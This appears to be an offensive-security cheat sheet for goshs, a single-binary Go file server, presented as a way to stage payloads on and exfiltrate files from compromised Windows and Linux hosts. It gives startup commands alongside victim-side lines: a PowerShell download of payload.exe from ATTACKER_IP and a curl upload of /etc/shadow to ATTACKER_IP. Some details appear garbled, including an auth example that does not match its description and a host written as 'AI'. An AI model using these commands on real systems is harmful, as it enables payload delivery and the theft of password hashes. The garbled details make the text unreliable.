# Introduction

+ goshs is a self-contained Go-based file-exfil/serving tool: a web file server that lets you pull/push files to/from Windows and Linux targets quickly.
+ Great for exfiltration and staging: start it on the attacker box and have the victim `curl`/`Invoke-WebRequest`/`wget` to it.
+ Single Go binary — no dependencies; supports SSL/TLS, basic auth, read-only or upload modes, and browser-based uploads.
+ An alternative to `python -m http.server` / impacket SMB flows, with nicer upload UX for Windows targets.

# Commands

1. **Start goshs with basic auth on port 8080:**
```bash
$ goshs -u ":pass" -p 8080
```
+ `user:pass` is the auth creds (empty user is fine); the web UI listens on :8080.

2. **Serve a specific directory with upload enabled (write-back):**
```bash
$ goshs -w -d /opt/loot -p 8000
```
+ `-w` allows uploads; victims can push files up, and you can GET them in a browser/curl.

3. **TLS mode so Windows targets trust it cleanly:**
```bash
$ goshs -s -p 8443
```
+ Victim-side (PowerShell): `IWR -SkipCertificateCheck https://AI:8443/payload.exe -o payload.exe`.

4. **Pull and push files from victim shells:**
```powershell
PS C:\> Invoke-WebRequest -Uri http://ATTACKER_IP:8080/payload.exe -OutFile C:\Temp\payload.exe
```
```bash
$ curl -F "file=@/etc/shadow" http://ATTACKER_IP:8080/upload
```
+ A `--cli` mode also exposes a console interface to browse the share without a browser.

## Options

+ `-u user:pass` — basic-auth credentials; `:pass` allows an empty username; `-p port` — listening port.
+ `-w` — enable write/upload (otherwise read-only share); `-d dir` — serving root directory.
+ `-s` — enable TLS/SSL transport.

## Notes

+ Install from github.com/p0dalirius/goshs (pre-built Go binaries in the release assets); drop the binary into PATH — Kali `apt install goshs` if packaged; Arch `yay -S goshs` if in AUR.
+ The web UI also allows browser-based upload — handy when a compromised host has a GUI.
+ Combine with impacket's `smbserver.py` for legacy Windows push; goshs does the same job over HTTP with less SMB signature footprint.
+ Always bind with a password and SSL when staging over untrusted networks — otherwise anyone on the LAN can read your loot.
